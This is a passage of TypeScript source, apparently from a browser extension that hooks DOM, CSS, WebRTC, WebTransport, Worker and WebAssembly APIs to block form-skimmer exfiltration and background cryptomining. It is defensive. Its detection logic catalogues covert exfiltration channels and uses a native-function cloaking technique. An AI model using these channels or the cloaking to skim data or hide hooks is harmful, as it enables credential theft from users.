    'TRACK'
  ]);

  function isIframeSrcdocAllowed(html: string): boolean {
    if (!html) return true;
    if (!inspectIncomingHtmlAllowed(html)) return false;
    if (isActive('skimmerGuard') && isSecretExfilWindowActive() && /<(?:script|iframe)\b/i.test(html)) {
      emitSignal({
        type: 'SKIMMER_EXFIL',
        score: 90,
        severity: 'high',
        title: pick(
          cfg.locale,
          '已阻斷透過 iframe srcdoc 逃逸沙盒竊取敏感資料',
          'Blocked iframe srcdoc Sandbox-Escape Exfiltration'
        ),
        summary: pick(
          cfg.locale,
          '偵測到敏感欄位遭讀取後立即於 iframe srcdoc 植入腳本，已即時阻斷。',
          'Blocked script injection into <iframe srcdoc> immediately following sensitive field access.'
        ),
        technicalDetail: 'Blocked <iframe srcdoc> script/frame injection during active secret-read window',
        actionTaken: 'blocked'
      });
      return false;
    }
    return true;
  }

  // Initial form action snapshot store (declared here so the unified attribute guard has zero TDZ risk)
  const formInitialAction = new WeakMap<HTMLFormElement, string>();

  function isElementAttributeAllowed(el: Element, rawName: string, rawValue: string): boolean {
    const lower = (rawName || '').toLowerCase();
    // Snapshot original server-rendered form action BEFORE any script mutates action/formaction via setAttribute/setAttributeNS/setAttributeNode!
    if (lower === 'action' || lower === 'formaction') {
      snapshotFormAction(el);
      return true;
    }
    if (!rawValue) return true;
    const tag = (el.tagName || '').toUpperCase();
    const val = String(rawValue);
    if (tag === 'META' && lower === 'content' && (el.getAttribute('http-equiv') || '').toLowerCase() === 'refresh') {
      return checkMetaRefreshAllowed(val);
    }
    if (lower === 'ping' && (tag === 'A' || tag === 'AREA')) {
      return checkPingListAllowed(val);
    }
    if (lower === 'style') {
      return checkCssTextAllowed(val);
    }
    if (tag === 'BASE' && lower === 'href') {
      return checkBaseHrefAllowed(val);
    }
    if (tag === 'IFRAME' && lower === 'srcdoc') {
      return isIframeSrcdocAllowed(val);
    }
    if ((tag === 'IFRAME' || tag === 'OBJECT' || tag === 'EMBED') && (lower === 'src' || lower === 'data')) {
      if (!checkFrameOrPopupRealmUrlAllowed(val, `${tag.toLowerCase()}[${lower}]`)) return false;
    }
    if ((lower === 'srcset' || lower === 'imagesrcset') && SUBRESOURCE_TAGS.has(tag)) {
      return checkSrcsetAllowed(val);
    }
    if (tag === 'INPUT' && lower === 'src') {
      return checkOutboundRequest(val, 0, 'subresource');
    }
    if (
      (lower === 'src' || lower === 'href' || lower === 'xlink:href' || lower === 'data' || lower === 'poster') &&
      SUBRESOURCE_TAGS.has(tag)
    ) {
      if (tag === 'IFRAME' && lower === 'src' && isBenignInteractiveWidgetIframeLoad(el, val)) {
        return true;
      }
      return checkOutboundRequest(val, 0, 'subresource');
    }
    return true;
  }

  const origSetAttribute = Element.prototype.setAttribute;
  try {
    Element.prototype.setAttribute = cloakAsNative(function (this: Element, name: string, value: string): void {
      if (!isElementAttributeAllowed(this, name, value)) return;
      return origSetAttribute.call(this, name, value);
    }, 'setAttribute');
  } catch {
    // Ignore
  }

  const origSetAttributeNS = Element.prototype.setAttributeNS;
  if (origSetAttributeNS) {
    try {
      Element.prototype.setAttributeNS = cloakAsNative(function (
        this: Element,
        namespace: string | null,
        qualifiedName: string,
        value: string
      ): void {
        if (!isElementAttributeAllowed(this, qualifiedName, value)) return;
        return origSetAttributeNS.call(this, namespace, qualifiedName, value);
      }, 'setAttributeNS');
    } catch {
      // Ignore
    }
  }

  // Close DOM Level-2 Attr / NamedNodeMap attribute injection bypasses (`setAttributeNode`, `attributes.setNamedItem`, `attr.value`)
  const origSetAttrNode = Element.prototype.setAttributeNode;
  if (origSetAttrNode) {
    try {
      Element.prototype.setAttributeNode = cloakAsNative(function (this: Element, attr: Attr): Attr | null {
        if (attr && !isElementAttributeAllowed(this, attr.name, attr.value)) {
          throw new DOMException('Blocked by Basalt Outbound Guard', 'SecurityError');
        }
        return origSetAttrNode.call(this, attr);
      }, 'setAttributeNode');
    } catch {
      // Ignore
    }
  }

  const origSetAttrNodeNS = Element.prototype.setAttributeNodeNS;
  if (origSetAttrNodeNS) {
    try {
      Element.prototype.setAttributeNodeNS = cloakAsNative(function (this: Element, attr: Attr): Attr | null {
        if (attr && !isElementAttributeAllowed(this, attr.name, attr.value)) {
          throw new DOMException('Blocked by Basalt Outbound Guard', 'SecurityError');
        }
        return origSetAttrNodeNS.call(this, attr);
      }, 'setAttributeNodeNS');
    } catch {
      // Ignore
    }
  }

  if (typeof NamedNodeMap !== 'undefined') {
    const attrMapToOwner = new WeakMap<NamedNodeMap, Element>();
    const elAttrsDesc = Object.getOwnPropertyDescriptor(Element.prototype, 'attributes');
    if (elAttrsDesc && typeof elAttrsDesc.get === 'function') {
      const origAttrsGet = elAttrsDesc.get;
      try {
        Object.defineProperty(Element.prototype, 'attributes', {
          configurable: true,
          enumerable: elAttrsDesc.enumerable,
          get: cloakAsNative(function (this: Element): NamedNodeMap {
            const map = origAttrsGet.call(this);
            if (map) attrMapToOwner.set(map, this);
            return map;
          }, 'get attributes')
        });
      } catch {
        // Ignore
      }
    }

    const origSetNamedItem = NamedNodeMap.prototype.setNamedItem;
    if (origSetNamedItem) {
      try {
        NamedNodeMap.prototype.setNamedItem = cloakAsNative(function (this: NamedNodeMap, attr: Attr): Attr | null {
          const owner = attrMapToOwner.get(this) || (this.length > 0 ? this[0]?.ownerElement : null);
          if (owner && attr && !isElementAttributeAllowed(owner, attr.name, attr.value)) {
            throw new DOMException('Blocked by Basalt Outbound Guard', 'SecurityError');
          }
          return origSetNamedItem.call(this, attr);
        }, 'setNamedItem');
      } catch {
        // Ignore
      }
    }

    const origSetNamedItemNS = NamedNodeMap.prototype.setNamedItemNS;
    if (origSetNamedItemNS) {
      try {
        NamedNodeMap.prototype.setNamedItemNS = cloakAsNative(function (this: NamedNodeMap, attr: Attr): Attr | null {
          const owner = attrMapToOwner.get(this) || (this.length > 0 ? this[0]?.ownerElement : null);
          if (owner && attr && !isElementAttributeAllowed(owner, attr.name, attr.value)) {
            throw new DOMException('Blocked by Basalt Outbound Guard', 'SecurityError');
          }
          return origSetNamedItemNS.call(this, attr);
        }, 'setNamedItemNS');
      } catch {
        // Ignore
      }
    }
  }

  if (typeof Attr !== 'undefined') {
    const attrValDesc = Object.getOwnPropertyDescriptor(Attr.prototype, 'value');
    if (attrValDesc && typeof attrValDesc.set === 'function') {
      const origAttrValSet = attrValDesc.set;
      try {
        Object.defineProperty(Attr.prototype, 'value', {
          configurable: true,
          enumerable: attrValDesc.enumerable,
          get: attrValDesc.get,
          set: cloakAsNative(function (this: Attr, val: string): void {
            if (this.ownerElement && !isElementAttributeAllowed(this.ownerElement, this.name, String(val ?? ''))) {
              return;
            }
            origAttrValSet.call(this, val);
          }, 'set value')
        });
      } catch {
        // Ignore
      }
    }
  }

  if (typeof EventSource !== 'undefined') {
    const OrigEventSource = window.EventSource;
    const WrappedEventSource = cloakAsNative(
      new Proxy(OrigEventSource, {
        construct(target, args, newTarget) {
          const urlStr = String(args[0] ?? '');
          if (!checkOutboundRequest(urlStr, 0, 'subresource')) {
            throw new DOMException('Blocked by Basalt Outbound Guard', 'SecurityError');
          }
          return Reflect.construct(target, args, newTarget);
        }
      }),
      'EventSource'
    );
    try {
      window.EventSource = WrappedEventSource;
    } catch {
      // Ignore
    }
  }

  // WebRTC ICE / TURN Credential Exfiltration Guard (`RTCPeerConnection`)
  if (typeof RTCPeerConnection !== 'undefined') {
    const OrigRTC = window.RTCPeerConnection;

    function checkIceConfigAllowed(config?: RTCConfiguration): boolean {
      if (!isActive('skimmerGuard') || !config?.iceServers) return true;
      const now = SafeDateNow();
      const res = inspectWebRtcIceExfiltration(
        {
          pageUrl: location.href,
          iceServers: config.iceServers,
          hasPopulatedSensitiveField: hasPopulatedSensitiveOnPage,
          msSinceSecretDomRead: elapsedSince(getEffectiveSecretDomReadAt(), now),
          msSinceCrossSiteSecretRead: elapsedSince(lastCrossSiteSecretReadAt, now),
          msSinceSensitiveInputEvent: elapsedSince(lastSensitiveInputEventAt, now)
        },
        cfg.locale
      );
      if (res.shouldBlock) {
        emitSignal({
          type: 'WEBRTC_OR_WORKER_EXFIL',
          score: 90,
          severity: 'high',
          title: pick(
            cfg.locale,
            '已阻斷透過 WebRTC 隱蔽通道跨站外傳表單資料',
            'Blocked Covert WebRTC Cross-Site Skimmer Channel'
          ),
          summary: res.reason,
          technicalDetail: `Blocked RTCPeerConnection cross-site ICE/TURN server ${res.targetHost}`,
          actionTaken: 'blocked'
        });
        return false;
      }
      return true;
    }

    const WrappedRTC = cloakAsNative(
      new Proxy(OrigRTC, {
        construct(target, args, newTarget) {
          if (!checkIceConfigAllowed(args[0] as RTCConfiguration | undefined)) {
            throw new DOMException('Blocked by Basalt WebRTC Skimmer Guard', 'SecurityError');
          }
          return Reflect.construct(target, args, newTarget);
        }
      }),
      'RTCPeerConnection'
    );

    if (typeof OrigRTC.prototype.setConfiguration === 'function') {
      const origSetCfg = OrigRTC.prototype.setConfiguration;
      OrigRTC.prototype.setConfiguration = cloakAsNative(function (
        this: RTCPeerConnection,
        config?: RTCConfiguration
      ): void {
        if (!checkIceConfigAllowed(config)) {
          throw new DOMException('Blocked by Basalt WebRTC Skimmer Guard', 'SecurityError');
        }
        return origSetCfg.call(this, config);
      }, 'setConfiguration');
    }

    try {
      window.RTCPeerConnection = WrappedRTC;
    } catch {
      // Ignore
    }
  }

  // v1.4.0 Next-Gen Covert Network Primitives: `window.fetchLater()` & `window.WebTransport` (HTTP/3 QUIC)
  const winNetAny = window as unknown as Record<string, unknown>;
  if (typeof winNetAny.fetchLater === 'function') {
    const origFetchLater = (winNetAny.fetchLater as (...args: unknown[]) => unknown).bind(window);
    try {
      winNetAny.fetchLater = cloakAsNative(function (
        input: RequestInfo | URL,
        init?: RequestInit & { activateAfter?: number }
      ): unknown {
        const url = extractFetchTargetUrl(input);
        let bytes = estimatePayloadBytes(init?.body) + estimateCustomHeadersBytes(init?.headers);
        if (typeof Request !== 'undefined' && input instanceof Request) {
          bytes += estimateCustomHeadersBytes(input.headers);
          if (bytes === 0) {
            const m = (input.method || 'GET').toUpperCase();
            if (m !== 'GET' && m !== 'HEAD') bytes = 16;
          }
        }
        // fetchLater dispatches post-unload — always treat as an exit beacon when sensitive inputs were populated!
        if (!checkOutboundRequest(url, Math.max(bytes, 16), 'http', true)) {
          throw new TypeError('Blocked by Basalt Post-Unload Skimmer Guard');
        }
        return origFetchLater(input, init);
      }, 'fetchLater');
    } catch {
      // Ignore
    }
  }

  if (typeof winNetAny.WebTransport === 'function') {
    const OrigWebTransport = winNetAny.WebTransport as {
      new (url: string | URL, opts?: unknown): { close?: () => void };
      prototype: Record<string, unknown>;
    };
    const wtUrls = new WeakMap<object, string>();

    for (const streamMethod of ['createUnidirectionalStream', 'createBidirectionalStream'] as const) {
      const origStreamFn = OrigWebTransport.prototype?.[streamMethod];
      if (typeof origStreamFn === 'function') {
        try {
          OrigWebTransport.prototype[streamMethod] = cloakAsNative(function (
            this: { close?: () => void },
            ...sArgs: unknown[]
          ): Promise<unknown> {
            const targetUrl = wtUrls.get(this) || '';
            if (targetUrl && !checkOutboundRequest(targetUrl, 16, 'ws')) {
              try {
                this.close?.();
              } catch {
                // Ignore
              }
              return Promise.reject(new DOMException('Blocked by Basalt WebTransport Guard', 'SecurityError'));
            }
            return (origStreamFn as (...a: unknown[]) => Promise<unknown>).apply(this, sArgs);
          }, streamMethod);
        } catch {
          // Ignore
        }
      }
    }

    const WrappedWebTransport = cloakAsNative(
      new Proxy(OrigWebTransport, {
        construct(target, args, newTarget) {
          const urlStr = String(args[0] ?? '');
          if (!checkOutboundRequest(urlStr, 16, 'ws')) {
            throw new DOMException('Blocked by Basalt WebTransport Guard', 'SecurityError');
          }
          const wt = Reflect.construct(target, args, newTarget) as { close?: () => void };
          wtUrls.set(wt, urlStr);
          return wt;
        }
      }),
      'WebTransport'
    );
    try {
      winNetAny.WebTransport = WrappedWebTransport;
    } catch {
      // Ignore
    }
  }

  // v1.4.0 / v1.8.7 CSS Engine (`style.backgroundImage`, `setProperty`, `insertRule`, `@import "..."`, `image-set("...")`) & `FontFace` Guard
  const FAST_CSS_URL_CHECK_REGEX = /url\(|@import|image-set\(/i;
  const FAST_LOCAL_OR_CUSTOM_PORT_REGEX =
    /(?:localhost|\.local\b|\.internal\b|127\.|0\.0\.0\.0|192\.168\.|10\.\d|169\.254\.|172\.(?:1[6-9]|2\d|3[01])\.|100\.(?:6[4-9]|[7-9]\d|1[01]\d|12[0-7])\.|\[::|::1|:[0-9]{2,5}\b)/i;

  function isAnyOutboundExfilWindowActive(): boolean {
    const now = SafeDateNow();
    if (isSecretExfilWindowActive()) return true;
    if (lastCredentialStorageReadAt > 0 && now - lastCredentialStorageReadAt <= 2_500) return true;
    if (hasPopulatedSensitiveOnPage && hasSecretBeenReadOrKeylogged && lastPageExitOrHideAt > 0 && now - lastPageExitOrHideAt <= 2_500) {
      return true;
    }
    return false;
  }

  function checkCssTextAllowed(cssValue: string): boolean {
    if (!cssValue || !FAST_CSS_URL_CHECK_REGEX.test(cssValue)) return true;
    // Ultra-fast sub-microsecond exit for 99.99% of everyday CSS-in-JS / animation writes outside active credential windows!
    if (!isAnyOutboundExfilWindowActive() && !FAST_LOCAL_OR_CUSTOM_PORT_REGEX.test(cssValue)) {
      return true;
    }
    const urls = extractUrlsFromCssValue(cssValue);
    for (let i = 0; i < urls.length; i++) {
      if (!checkOutboundRequest(urls[i], 0, 'subresource')) {
        return false;
      }
    }
    return true;
  }

  const styleProxyCache = new WeakMap<CSSStyleDeclaration, CSSStyleDeclaration>();
  const proxyToRawStyle = new WeakMap<CSSStyleDeclaration, CSSStyleDeclaration>();

  function unwrapRawStyle(s: CSSStyleDeclaration): CSSStyleDeclaration {
    return proxyToRawStyle.get(s) || s;
  }

  if (typeof CSSStyleDeclaration !== 'undefined') {
    const origSetProp = CSSStyleDeclaration.prototype.setProperty;
    if (origSetProp) {
      try {
        CSSStyleDeclaration.prototype.setProperty = cloakAsNative(function (
          this: CSSStyleDeclaration,
          property: string,
          value: string | null,
          priority?: string
        ): void {
          if (value && !checkCssTextAllowed(String(value))) return;
          return origSetProp.call(unwrapRawStyle(this), property, value, priority);
        }, 'setProperty');
      } catch {
        // Ignore
      }
    }

    const origGetPropVal = CSSStyleDeclaration.prototype.getPropertyValue;
    if (origGetPropVal) {
      try {
        CSSStyleDeclaration.prototype.getPropertyValue = cloakAsNative(function (
          this: CSSStyleDeclaration,
          property: string
        ): string {
          return origGetPropVal.call(unwrapRawStyle(this), property);
        }, 'getPropertyValue');
      } catch {
        // Ignore
      }
    }

    const origRemoveProp = CSSStyleDeclaration.prototype.removeProperty;
    if (origRemoveProp) {
      try {
        CSSStyleDeclaration.prototype.removeProperty = cloakAsNative(function (
          this: CSSStyleDeclaration,
          property: string
        ): string {
          return origRemoveProp.call(unwrapRawStyle(this), property);
        }, 'removeProperty');
      } catch {
        // Ignore
      }
    }

    const origGetPropPrio = CSSStyleDeclaration.prototype.getPropertyPriority;
    if (origGetPropPrio) {
      try {
        CSSStyleDeclaration.prototype.getPropertyPriority = cloakAsNative(function (
          this: CSSStyleDeclaration,
          property: string
        ): string {
          return origGetPropPrio.call(unwrapRawStyle(this), property);
        }, 'getPropertyPriority');
      } catch {
        // Ignore
      }
    }

    const origItem = CSSStyleDeclaration.prototype.item;
    if (origItem) {
      try {
        CSSStyleDeclaration.prototype.item = cloakAsNative(function (
          this: CSSStyleDeclaration,
          index: number
        ): string {
          return origItem.call(unwrapRawStyle(this), index);
        }, 'item');
      } catch {
        // Ignore
      }
    }

    const cssTextDesc = Object.getOwnPropertyDescriptor(CSSStyleDeclaration.prototype, 'cssText');
    if (cssTextDesc && typeof cssTextDesc.set === 'function') {
      const origCssTextGet = cssTextDesc.get;
      const origCssTextSet = cssTextDesc.set;
      try {
        Object.defineProperty(CSSStyleDeclaration.prototype, 'cssText', {
          configurable: true,
          enumerable: cssTextDesc.enumerable,
          get: origCssTextGet
            ? cloakAsNative(function (this: CSSStyleDeclaration): string {
                return origCssTextGet.call(unwrapRawStyle(this));
              }, 'get cssText')
            : undefined,
          set: cloakAsNative(function (this: CSSStyleDeclaration, val: string): void {
            if (val && !checkCssTextAllowed(String(val))) return;
            origCssTextSet.call(unwrapRawStyle(this), val);
          }, 'set cssText')
        });
      } catch {
        // Ignore
      }
    }
  }

  function wrapStyleGetterWithProxy<T extends Element>(proto: T | undefined): void {
    if (!proto || typeof Proxy === 'undefined') return;
    const desc = Object.getOwnPropertyDescriptor(proto, 'style');
    if (!desc || typeof desc.get !== 'function') return;
    const origStyleGet = desc.get;
    const origStyleSet = desc.set;
    try {
      Object.defineProperty(proto, 'style', {
        configurable: true,
        enumerable: desc.enumerable,
        set: origStyleSet
          ? cloakAsNative(function (this: T, val: string): void {
              if (val && !checkCssTextAllowed(String(val))) return;
              origStyleSet.call(this, val);
            }, 'set style')
          : undefined,
        get: cloakAsNative(function (this: T): CSSStyleDeclaration {
          const rawStyle = origStyleGet.call(this) as CSSStyleDeclaration;
          if (!rawStyle) return rawStyle;
          let proxied = styleProxyCache.get(rawStyle);
          if (!proxied) {
            proxied = new Proxy(rawStyle, {
              get(target, prop) {
                const v = Reflect.get(target, prop, target);
                if (
                  typeof v === 'function' &&
                  typeof prop === 'string' &&
                  typeof CSSStyleDeclaration !== 'undefined' &&
                  prop in CSSStyleDeclaration.prototype &&
                  v === (CSSStyleDeclaration.prototype as unknown as Record<string, unknown>)[prop]
                ) {
                  return v;
                }
                return typeof v === 'function' ? v.bind(target) : v;
              },
              set(target, prop, value) {
                if (typeof value === 'string' && FAST_CSS_URL_CHECK_REGEX.test(value) && !checkCssTextAllowed(value)) {
                  return true;
                }
                return Reflect.set(target, prop, value, target);
              }
            });
            styleProxyCache.set(rawStyle, proxied);
            proxyToRawStyle.set(proxied, rawStyle);
          }
          return proxied;
        }, 'get style')
      });
    } catch {
      // Ignore
    }
  }

  if (typeof HTMLElement !== 'undefined') wrapStyleGetterWithProxy(HTMLElement.prototype);
  if (typeof SVGElement !== 'undefined') wrapStyleGetterWithProxy(SVGElement.prototype);

  if (typeof CSSStyleSheet !== 'undefined') {
    if (CSSStyleSheet.prototype.insertRule) {
      const origInsertRule = CSSStyleSheet.prototype.insertRule;
      try {
        CSSStyleSheet.prototype.insertRule = cloakAsNative(function (
          this: CSSStyleSheet,
          rule: string,
          index?: number
        ): number {
          if (rule && !checkCssTextAllowed(String(rule))) {
            throw new DOMException('Blocked by Basalt CSS Exfiltration Guard', 'SecurityError');
          }
          return index !== undefined ? origInsertRule.call(this, rule, index) : origInsertRule.call(this, rule);
        }, 'insertRule');
      } catch {
        // Ignore
      }
    }

    if (CSSStyleSheet.prototype.replaceSync) {
      const origReplaceSync = CSSStyleSheet.prototype.replaceSync;
      try {
        CSSStyleSheet.prototype.replaceSync = cloakAsNative(function (this: CSSStyleSheet, text: string): void {
          if (text && !checkCssTextAllowed(String(text))) {
            throw new DOMException('Blocked by Basalt CSS Exfiltration Guard', 'SecurityError');
          }
          return origReplaceSync.call(this, text);
        }, 'replaceSync');
      } catch {
        // Ignore
      }
    }

    if (CSSStyleSheet.prototype.replace) {
      const origReplace = CSSStyleSheet.prototype.replace;
      try {
        CSSStyleSheet.prototype.replace = cloakAsNative(function (
          this: CSSStyleSheet,
          text: string
        ): Promise<CSSStyleSheet> {
          if (text && !checkCssTextAllowed(String(text))) {
            return Promise.reject(new DOMException('Blocked by Basalt CSS Exfiltration Guard', 'SecurityError'));
          }
          return origReplace.call(this, text);
        }, 'replace');
      } catch {
        // Ignore
      }
    }

    const cssProtoAny = CSSStyleSheet.prototype as unknown as {
      addRule?: (selector?: string, style?: string, index?: number) => number;
    };
    if (typeof cssProtoAny.addRule === 'function') {
      const origAddRule = cssProtoAny.addRule;
      try {
        cssProtoAny.addRule = cloakAsNative(function (
          this: CSSStyleSheet,
          selector?: string,
          style?: string,
          index?: number
        ): number {
          if ((style && !checkCssTextAllowed(String(style))) || (selector && !checkCssTextAllowed(String(selector)))) {
            throw new DOMException('Blocked by Basalt CSS Exfiltration Guard', 'SecurityError');
          }
          return index !== undefined
            ? origAddRule.call(this, selector, style, index)
            : origAddRule.call(this, selector, style);
        }, 'addRule');
      } catch {
        // Ignore
      }
    }
  }

  if (typeof FontFace !== 'undefined') {
    const OrigFontFace = window.FontFace;
    const WrappedFontFace = cloakAsNative(
      new Proxy(OrigFontFace, {
        construct(target, args, newTarget) {
          const source = args[1];
          if (typeof source === 'string' && !checkCssTextAllowed(source)) {
            throw new DOMException('Blocked by Basalt FontFace Exfiltration Guard', 'SecurityError');
          }
          return Reflect.construct(target, args, newTarget);
        }
      }),
      'FontFace'
    );
    try {
      window.FontFace = WrappedFontFace;
    } catch {
      // Ignore
    }
  }

  // Close Web Animations API (`Element.prototype.animate`) CSS `url()` exfiltration bypass (zero overhead outside secret-read window!)
  if (typeof Element !== 'undefined' && typeof Element.prototype.animate === 'function') {
    const origElAnimate = Element.prototype.animate;
    try {
      Element.prototype.animate = cloakAsNative(function (
        this: Element,
        keyframes: Keyframe[] | PropertyIndexedKeyframes | null,
        options?: number | KeyframeAnimationOptions
      ): Animation {
        if (keyframes && isActive('skimmerGuard') && isSecretExfilWindowActive()) {
          const inspectKeyframeVal = (v: unknown): boolean => {
            if (typeof v === 'string') {
              return !FAST_CSS_URL_CHECK_REGEX.test(v) || checkCssTextAllowed(v);
            }
            if (Array.isArray(v)) {
              for (let j = 0; j < Math.min(v.length, 16); j++) {
                if (typeof v[j] === 'string' && FAST_CSS_URL_CHECK_REGEX.test(v[j]) && !checkCssTextAllowed(v[j])) {
                  return false;
                }
              }
            }
            return true;
          };
          if (Array.isArray(keyframes)) {
            for (let i = 0; i < Math.min(keyframes.length, 16); i++) {
              const kf = keyframes[i];
              if (!kf || typeof kf !== 'object') continue;
              const vals = Object.values(kf as Record<string, unknown>);
              for (let k = 0; k < Math.min(vals.length, 16); k++) {
                if (!inspectKeyframeVal(vals[k])) {
                  throw new DOMException('Blocked by Basalt CSS Exfiltration Guard', 'SecurityError');
                }
              }
            }
          } else if (typeof keyframes === 'object') {
            const vals = Object.values(keyframes as Record<string, unknown>);
            for (let k = 0; k < Math.min(vals.length, 16); k++) {
              if (!inspectKeyframeVal(vals[k])) {
                throw new DOMException('Blocked by Basalt CSS Exfiltration Guard', 'SecurityError');
              }
            }
          }
        }
        return origElAnimate.call(this, keyframes, options);
      }, 'animate');
    } catch {
      // Ignore
    }
  }

  // Inline `setAttribute('style', ...)` is enforced inside the unified `isElementAttributeAllowed` wrapper above.

  // Web Worker / SharedWorker Off-Main-Thread Escape Guard +
  // Background Hidden-Tab / High-Risk-Tab Compute Hijacking Guard
  let spawnedWorkerCount = 0;
  let wasmOrWebGpuUsed = false;
  let computeHijackBlocked = false;
  let tabWasEverForegroundOrInteracted =
    typeof document !== 'undefined' && document.visibilityState === 'visible';
  document.addEventListener(
    'visibilitychange',
    () => {
      if (document.visibilityState === 'visible') {
        tabWasEverForegroundOrInteracted = true;
      }
    },
    true
  );
  window.addEventListener(
    'pointerdown',
    (ev) => {
      if (ev.isTrusted) tabWasEverForegroundOrInteracted = true;
    },
    true
  );
  const activeWorkers = new Set<Worker>();
  const untrustedWorkers = new WeakSet<object>();

  function evaluateAndEnforceComputeGuard(): boolean {
    if (!isActive('runtimeIsolation')) return true;
    if (computeHijackBlocked) return false;

    const currentlyHidden = Boolean(document.hidden || document.visibilityState === 'hidden');
    const isUnvisitedHiddenTab = !tabWasEverForegroundOrInteracted && currentlyHidden;
    if (
      shouldBlockComputeHijacking({
        workerCount: spawnedWorkerCount,
        wasmOrWebGpuUsed,
        isHiddenTab: isUnvisitedHiddenTab,
        tabRiskScore: localTabRiskScore
      })
    ) {
      computeHijackBlocked = true;
      for (const w of activeWorkers) {
        try {
          w.terminate();
        } catch {
          // Ignore
        }
      }
      activeWorkers.clear();
      emitSignal({
        type: 'COMPUTE_HIJACKING',
        score: 65,
        severity: 'high',
        title: pick(
          cfg.locale,
          '已自動終止背景分頁異常多執行緒算力佔用（防挖礦）',
          'Terminated Background Multi-Worker Compute Hijacking'
        ),
        summary: pick(
          cfg.locale,
          '偵測到隱藏或異常分頁在背景大量啟動 Web Worker 搭配 WebAssembly / WebGPU 佔用處理器資源，已自動終止。',
          'A hidden or anomalous tab spawned multiple Web Workers with WebAssembly/WebGPU compute and was terminated.'
        ),
        technicalDetail: `Terminated background compute pool (workers=${spawnedWorkerCount}, hidden=${currentlyHidden}, risk=${localTabRiskScore})`,
        actionTaken: 'blocked',
        silentUi: currentlyHidden
      });
      return false;
    }
    return true;
  }

  if (typeof Worker !== 'undefined') {
    const OrigWorker = window.Worker;
    const origWorkerPost = OrigWorker.prototype.postMessage;

    OrigWorker.prototype.postMessage = cloakAsNative(function (this: Worker, message: unknown, ...rest: unknown[]): void {
      if (isActive('skimmerGuard') && untrustedWorkers.has(this) && isSecretExfilWindowActive()) {
        try {
          this.terminate();
        } catch {
          // Ignore
        }
        emitSignal({
          type: 'WEBRTC_OR_WORKER_EXFIL',
          score: 90,
          severity: 'high',
          title: pick(
            cfg.locale,
            '已阻斷透過動態背景 Worker 執行緒偷傳敏感表單資料',
            'Blocked Sensitive Form Exfiltration via Ephemeral Web Worker'
          ),
          summary: pick(
            cfg.locale,
            '偵測到網頁讀取敏感欄位瞬間立即將資料導入不受控的 Blob / 跨站背景執行緒企圖繞過網路監控，已立即終止該執行緒。',
            'Script attempted to pipe data into an unhooked Blob/cross-site Web Worker immediately after accessing sensitive fields. Worker terminated.'
          ),
          technicalDetail: 'Terminated untrusted/Blob Worker postMessage during active sensitive-input window',
          actionTaken: 'blocked'
        });
        return;
      }
      return (origWorkerPost as (...args: unknown[]) => void).apply(this, [message, ...rest]);
    }, 'postMessage');

    const WrappedWorker = cloakAsNative(
      new Proxy(OrigWorker, {
        construct(target, args, newTarget) {
          const rawUrl = String(args[0] ?? '');
          const absUrl = resolveUrlSafe(rawUrl);
          if (absUrl && !checkLocalhostProbe(absUrl)) {
            throw new DOMException('Blocked by Basalt Local Network Guard', 'SecurityError');
          }
          spawnedWorkerCount++;
          if (!evaluateAndEnforceComputeGuard()) {
            throw new DOMException('Blocked by Basalt Compute Isolation Guard', 'SecurityError');
          }
          const w = Reflect.construct(target, args, newTarget) as Worker;
          if (activeWorkers.size < 16) activeWorkers.add(w);
          if (
            rawUrl.startsWith('blob:') ||
            rawUrl.startsWith('data:') ||
            (absUrl && !isSameSite(location.href, absUrl))
          ) {
            untrustedWorkers.add(w);
          }
          return w;
        }
      }),
      'Worker'
    );

    try {
      window.Worker = WrappedWorker;
    } catch {
      // Ignore
    }
  }

  if (typeof SharedWorker !== 'undefined') {
    const OrigSharedWorker = window.SharedWorker;
    const WrappedSharedWorker = cloakAsNative(
      new Proxy(OrigSharedWorker, {
        construct(target, args, newTarget) {
          const rawUrl = String(args[0] ?? '');
          const absUrl = resolveUrlSafe(rawUrl);
          if (absUrl && !checkLocalhostProbe(absUrl)) {
            throw new DOMException('Blocked by Basalt Local Network Guard', 'SecurityError');
          }
          const sw = Reflect.construct(target, args, newTarget) as SharedWorker;
          const isUntrusted =
            rawUrl.startsWith('blob:') ||
            rawUrl.startsWith('data:') ||
            (absUrl && !isSameSite(location.href, absUrl));
          if (isUntrusted && sw.port) {
            const origPortPost = sw.port.postMessage.bind(sw.port);
            sw.port.postMessage = cloakAsNative(function (message: unknown, ...rest: unknown[]): void {
              if (isActive('skimmerGuard') && isSecretExfilWindowActive()) {
                emitSignal({
                  type: 'WEBRTC_OR_WORKER_EXFIL',
                  score: 90,
                  severity: 'high',
                  title: pick(
                    cfg.locale,
                    '已阻斷透過 SharedWorker 背景執行緒偷傳敏感表單資料',
                    'Blocked Sensitive Form Exfiltration via SharedWorker'
                  ),
                  summary: pick(
                    cfg.locale,
                    '偵測到敏感欄位存取後立即傳入動態 SharedWorker 執行緒，已攔截該訊息。',
                    'Blocked message to untrusted/Blob SharedWorker immediately following sensitive field access.'
                  ),
                  technicalDetail: 'Blocked untrusted SharedWorker.port.postMessage during sensitive window',
                  actionTaken: 'blocked'
                });
                return;
              }
              return (origPortPost as (...args: unknown[]) => void)(message, ...rest);
            }, 'postMessage');
          }
          return sw;
        }
      }),
      'SharedWorker'
    );
    try {
      window.SharedWorker = WrappedSharedWorker;
    } catch {
      // Ignore
    }
  }

  if (typeof WebAssembly !== 'undefined') {
    const origInstantiate = WebAssembly.instantiate;
    if (typeof origInstantiate === 'function') {
      try {
        WebAssembly.instantiate = cloakAsNative(function (...args: unknown[]): Promise<unknown> {
          wasmOrWebGpuUsed = true;
          if (!evaluateAndEnforceComputeGuard()) {
            return Promise.reject(new DOMException('Blocked by Basalt Compute Isolation Guard', 'SecurityError'));
          }
          return (origInstantiate as (...a: unknown[]) => Promise<unknown>).apply(WebAssembly, args);
        }, 'instantiate') as typeof WebAssembly.instantiate;
      } catch {
        // Ignore
      }
    }
    const origInstStream = WebAssembly.instantiateStreaming;
    if (typeof origInstStream === 'function') {
      try {
        WebAssembly.instantiateStreaming = cloakAsNative(function (
          ...args: unknown[]
        ): Promise<WebAssembly.WebAssemblyInstantiatedSource> {
          wasmOrWebGpuUsed = true;
          if (!evaluateAndEnforceComputeGuard()) {
            return Promise.reject(new DOMException('Blocked by Basalt Compute Isolation Guard', 'SecurityError'));
          }
          return (origInstStream as (...a: unknown[]) => Promise<WebAssembly.WebAssemblyInstantiatedSource>).apply(
            WebAssembly,
            args
          );
        }, 'instantiateStreaming');
      } catch {
        // Ignore
      }
    }
  }

  const navGpu = safeProp<{ requestAdapter?: (...a: unknown[]) => Promise<unknown> }>(navigator, 'gpu');
